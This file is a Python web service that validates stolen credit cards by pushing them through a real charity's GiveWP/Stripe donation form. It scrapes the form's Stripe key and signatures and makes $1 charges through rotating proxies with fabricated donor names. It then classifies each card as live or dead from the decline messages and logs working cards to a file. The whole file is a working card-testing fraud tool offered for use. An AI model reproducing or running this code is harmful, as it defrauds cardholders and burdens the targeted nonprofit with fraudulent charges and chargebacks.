import asyncio
import random
import time
import json
import uuid
import pathlib
from aiohttp import web
import httpx
from html import unescape
from bs4 import BeautifulSoup


def load_proxies_from_file(filename="proxy.txt"):
    proxies = []
    try:
        with open(filename, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split(":")
                if len(parts) == 4:
                    ip, port, user, password = parts
                    proxy_url = f"http://{user}:{password}@{ip}:{port}"
                    proxies.append(proxy_url)
                else:
                    print(f"Proxy format error (harus ip:port:user:pass): {line}")
    except FileNotFoundError:
        print(f"File {filename} tidak ditemukan.")
    return proxies


def gets(s, start, end):
    try:
        start_index = s.index(start) + len(start)
        end_index = s.index(end, start_index)
        return s[start_index:end_index]
    except ValueError:
        return None


def map_error_message(result: str) -> str:
    lower_result = result.lower()

    # Daftar error yang masuk kategori LIVE dengan tanda ❎
    live_errors = [
        'insufficient funds',
        'your card has insufficient funds.',
        'your card does not support this type of purchase.',
        'ccn live',
        'transaction not allowed',
        'three_d_secure_redirect',
        'card_error_authentication_required',
        '3d challenge required',
        'invalid cvc',
        "card's security code is invalid",
        "card’s security code is incorrect",
        "card's security code or expiration date is incorrect"
    ]

    if 'that username is already taken' in lower_result:
        return 'Username Already Taken ❌'

    for err in live_errors:
        if err in lower_result:
            if 'invalid cvc' in lower_result:
                return "Invalid CVC ❎"
            if 'customer authentication is required to complete this transaction. please complete the verification steps issued by your payment provider.' in lower_result:
                return "3D Challenge Required ❎"
            if 'insufficient funds' in lower_result or 'your card has insufficient funds.' in lower_result:
                return "Insufficient Funds ❎"
            if 'your card does not support this type of purchase.' in lower_result:
                return "Card does not support this type of purchase ❎"
            return result + " ❎"

    # Error mappings selain kategori LIVE (kanan 🚫)
    error_mappings = {
        'incorrect_cvc': 'CCN Live ❎',  # dianggap live juga
        'generic_decline': 'Generic Declined 🚫',
        'do not honor': 'Do Not Honor 🚫',
        'fraudulent': 'Fraudulent 🚫',
        'setup_intent_authentication_failure': 'Setup Intent Authentication Failure 🚫',
        'stolen card': 'Stolen Card 🚫',
        'lost_card': 'Lost Card 🚫',
        'pickup_card': 'Pickup Card 🚫',
        'your card number is incorrect.': 'Incorrect Card Number 🚫',
        'your card number is invalid.': 'Incorrect Card Number 🚫',
        'incorrect_number': 'Incorrect Card Number 🚫',
        'expired_card': 'Expired Card 🚫',
        'captcha required': 'Captcha Required 🚫',
        'invalid expiry year': 'Expiration Year Invalid 🚫',
        'invalid expiry month': 'Expiration Month Invalid 🚫',
        'invalid account': 'Dead card 🚫',
        'invalid api key provided': 'Stripe api key invalid 🚫',
        'testmode_charges_only': 'Stripe testmode charges only 🚫',
        'api_key_expired': 'Stripe api key expired 🚫',
        'your account cannot currently make live charges.': 'Stripe account cannot currently make live charges 🚫',
        'your card was declined.': 'Your card was declined 🚫',
    }

    for key, val in error_mappings.items():
        if key in lower_result:
            return val

    return result


async def create_payment_method(fullz, session):
    try:
        cc, mes, ano, cvv = fullz.split("|")

        # FORMAT dan VALIDASI MASA BERLAKU KARTU
        # Pastikan bulan selalu dua digit, tambahkan leading zero jika perlu
        mes = mes.zfill(2)

        # Jika tahun 4 digit, ambil 2 digit terakhir
        if len(ano) == 4:
            ano = ano[-2:]

        current_year = int(time.strftime("%y"))   # Tahun sekarang (2 digit)
        current_month = int(time.strftime("%m"))  # Bulan sekarang (2 digit)

        # Validasi bulan expiry
        try:
            expiry_month = int(mes)
        except ValueError:
            return {"html": "", "paid": False, "error": "Expiration Month Invalid"}

        if expiry_month < 1 or expiry_month > 12:
            return {"html": "", "paid": False, "error": "Expiration Month Invalid"}

        # Validasi tahun expiry
        try:
            expiry_year = int(ano)
        except ValueError:
            return {"html": "", "paid": False, "error": "Expiration Year Invalid"}

        if expiry_year < current_year:
            return {"html": "", "paid": False, "error": "Expiration Year Invalid 🚫"}
        elif expiry_year == current_year and expiry_month < current_month:
            return {"html": "", "paid": False, "error": "Expiration Month Invalid 🚫"}

        # ==== Lanjutan kode asli, tanpa perubahan ====
        firstname = "renan" + str(random.randint(9999, 574545))
        lastname = "senom" + str(random.randint(9999, 574545))
        user = "rensen" + str(random.randint(9999, 574545))
        mail = "rensen" + str(random.randint(9999, 574545)) + "@gmail.com"
        pwd = "Rensen" + str(random.randint(9999, 574545)) + "#&$+"

        headers = {
            'Referer': 'https://beyondlimitsfoundation.com/donate-online/',
            'Upgrade-Insecure-Requests': '1',
            'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36',
            'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Linux"',
        }

        params = {
            'givewp-route': 'donation-form-view',
            'form-id': '32756',
            'locale': 'en_US',
        }

        response = await session.get('https://beyondlimitsfoundation.com/', params=params, headers=headers)

        sig = gets(response.text, 'givewp-route=donate&givewp-route-signature=', '&')
        exp = gets(response.text, 'givewp-donate&givewp-route-signature-expiration=', '"')
        pk = gets(response.text, '"stripeKey":"', '"')
        acc = gets(response.text, '"stripeConnectedAccountId":"', '"')

        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'multipart/form-data; boundary=----WebKitFormBoundaryQEVlwgLgBHuQxE7H',
            'origin': 'https://beyondlimitsfoundation.com',
            'priority': 'u=1, i',
            'referer': 'https://beyondlimitsfoundation.com/?givewp-route=donation-form-view&form-id=32756&locale=en_US',
            'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Linux"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36',
        }

        params = {
            'givewp-route': 'donate',
            'givewp-route-signature': sig,
            'givewp-route-signature-id': 'givewp-donate',
            'givewp-route-signature-expiration': exp,
        }

        files = {
            'amount': (None, '1'),
            'currency': (None, 'USD'),
            'donationType': (None, 'single'),
            'formId': (None, '32756'),
            'gatewayId': (None, 'stripe_payment_element'),
            'firstName': (None, 'rana'),
            'lastName': (None, 'senoman'),
            'email': (None, 'rensen1209@gmail.com'),
            'anonymous': (None, 'false'),
            'comment': (None, ''),
            'donationBirthday': (None, ''),
            'originUrl': (None, 'https://beyondlimitsfoundation.com/donate-online/'),
            'isEmbed': (None, 'true'),
            'embedId': (None, 'give-form-shortcode-1'),
            'locale': (None, 'en_US'),
            'gatewayData[stripePaymentMethod]': (None, 'card'),
            'gatewayData[stripePaymentMethodIsCreditCard]': (None, 'true'),
            'gatewayData[formId]': (None, '32756'),
            'gatewayData[stripeKey]': (None, pk),
            'gatewayData[stripeConnectedAccountId]': (None, acc),
        }

        response = await session.post('https://beyondlimitsfoundation.com/', params=params, headers=headers, files=files)

        cs2_full = gets(response.text, '"clientSecret":"', '"')
        
        cs2 = None
        if cs2_full and cs2_full.startswith("pi_"):
            cs2 = cs2_full.split('_secret')[0]

        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Linux"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36',
        }

        data = {
            'return_url':'https://beyondlimitsfoundation.com/donate-online/?givewp-event=donation-completed&givewp-listener=show-donation-confirmation-receipt&givewp-receipt-id=0d0afa383d594b2491d455cfb4a6ec22&givewp-embed-id=give-form-shortcode-1',
            'payment_method_data[billing_details][name]':'rana senoman',
            'payment_method_data[billing_details][email]':'rensen1209@gmail.com',
            'payment_method_data[billing_details][address][country]':'ID',
            'payment_method_data[type]':'card',
            'payment_method_data[card][number]': cc,
            'payment_method_data[card][cvc]': cvv,
            'payment_method_data[card][exp_year]': ano,
            'payment_method_data[card][exp_month]': mes,
            'payment_method_data[allow_redisplay]':'unspecified',
            'payment_method_data[payment_user_agent]':'stripe.js/ee811adf1a; stripe-js-v3/ee811adf1a; payment-element; deferred-intent; autopm',
            'payment_method_data[referrer]':'https://beyondlimitsfoundation.com',
            'payment_method_data[time_on_page]':'187417',
            'payment_method_data[client_attribution_metadata][client_session_id]':'fa467d57-9a9a-4f18-8b84-0ed573e8f9a7',
            'payment_method_data[client_attribution_metadata][merchant_integration_source]':'elements',
            'payment_method_data[client_attribution_metadata][merchant_integration_subtype]':'payment-element',
            'payment_method_data[client_attribution_metadata][merchant_integration_version]':'2021',
            'payment_method_data[client_attribution_metadata][payment_intent_creation_flow]':'deferred',
            'payment_method_data[client_attribution_metadata][payment_method_selection_flow]':'automatic',
            'payment_method_data[client_attribution_metadata][elements_session_config_id]':'266763bb-7020-4517-bbf3-75b1862aad67',
            'payment_method_data[guid]':'dc96ecaa-a1f1-4902-8711-3ee4ad74dacc4b7b17',
            'payment_method_data[muid]':'1ffd2b19-8de1-4a4a-a4ad-469ad778554b99d733',
            'payment_method_data[sid]':'2526593c-aaf4-4288-82f4-04bc4413d19c026b62',
            'expected_payment_method_type':'card',
            'client_context[currency]':'usd',
            'client_context[mode]':'payment',
            'use_stripe_sdk':'true',
            'key': pk,
            '_stripe_account': acc,
            'client_secret': cs2_full
        }

        response = await session.post(
            f'https://api.stripe.com/v1/payment_intents/{cs2}/confirm',
            headers=headers,
            data=data,
            follow_redirects=True
        )

        html_text = response.text
        soup = BeautifulSoup(html_text, 'html.parser')
        paid_tag = soup.find("span", class_="pmpro_list_item_value pmpro_tag pmpro_tag-success")

        status_paid = False
        if paid_tag and paid_tag.text.strip().lower() == "paid":
            status_paid = True

        return {"html": html_text, "paid": status_paid}

    except Exception as e:
        return {"html": "", "paid": False, "error": str(e)}


async def charge_resp(result):
    try:
        if isinstance(result, dict):
            if result.get("paid"):
                return "Charged $1 🔥"
            else:
                if result.get("error"):
                    return map_error_message(result.get("error"))
                return "Payment not received ❌"

        result_str = result if isinstance(result, str) else str(result)
        lower_result = result_str.lower()

        charged_responses = [
            "succeeded",
            "charge succeeded",
            "payment_intent succeeded",
            "paid",
            "payment successful",
            "payment complete",
            "payment processed",
            "payment intent succeeded",
            "payment confirmation",
            "approved",
            "transaction complete",
            "transaction approved",
            "card charged",
            "charge complete",
            "payment received",
            "authorization succeeded",
            "captured",
            "payment accepted",
            "payment authorized",
            "payment processed successfully",
        ]

        for charged_phrase in charged_responses:
            if charged_phrase in lower_result:
                return "Charged $1 🔥"

        mapped = map_error_message(result_str)
        if mapped != result_str:
            return mapped

        return result_str + " 🚫"

    except Exception as e:
        return f"{str(e)} 🚫"


async def multi_checking(fullz, proxies):
    start = time.time()
    if not proxies:
        return "No proxies loaded."

    proxy = random.choice(proxies)

    async with httpx.AsyncClient(timeout=40, proxy=proxy) as session:
        result = await create_payment_method(fullz, session)
        response = await charge_resp(result)
    elapsed = round(time.time() - start, 2)

    error_message = ""
    try:
        html_content = result["html"] if isinstance(result, dict) else result
        json_resp = json.loads(html_content)
        if "error" in json_resp:
            error_message = unescape(json_resp["error"].get("message", "")).strip()
    except Exception:
        try:
            soup = BeautifulSoup(result["html"] if isinstance(result, dict) else result, 'html.parser')
            error_div = soup.find('div', {'id': 'pmpro_message_bottom'})
            if error_div:
                error_message = error_div.get_text(strip=True)
        except Exception:
            pass

    if error_message:
        mapped_error = map_error_message(error_message)
        if "❎" not in mapped_error and "🔥" not in mapped_error and "🚫" not in mapped_error:
            mapped_error += " 🚫"
        if mapped_error == "3D Challenge Required ❎":
            return f"{fullz}\n3D Challenge Required ❎ {elapsed}s"
        else:
            return f"{fullz} {mapped_error} {elapsed}s"

    if response == "3D Challenge Required ❎":
        return f"{fullz}\n3D Challenge Required ❎ {elapsed}s"

    resp = f"{fullz} {response} {elapsed}s"

    if any(keyword in response for keyword in ["Charged $1 🔥", "CCN Live ❎", "CVV LIVE ❎", "Insufficient Funds ❎", "Card does not support this type of purchase ❎", "Transaction not allowed ❎", "3D Challenge Required ❎", "Invalid CVC ❎"]):
        with open("charge.txt", "a", encoding="utf-8") as file:
            file.write(resp + "\n")

    return resp


async def check_card(request):
    try:
        data = await request.json()
    except Exception:
        return web.json_response({"error": "Invalid JSON body"}, status=400)

    cc = data.get("cc")
    if not cc:
        return web.json_response({"error": "Missing 'cc' field"}, status=400)

    proxies = request.app.get("proxies", [])

    try:
        result = await multi_checking(cc, proxies)
        return web.json_response({"result": result})
    except Exception as e:
        return web.json_response({"error": str(e)}, status=500)


async def index(request):
    path = pathlib.Path(__file__).parent / "index.html"
    return web.FileResponse(path)


async def init_app():
    app = web.Application()
    app["proxies"] = load_proxies_from_file("proxy.txt")
    app.router.add_get("/", index)
    app.router.add_post("/check-card", check_card)
    return app


if __name__ == "__main__":
    app = asyncio.run(init_app())
    web.run_app(app, host="0.0.0.0", port=8080)
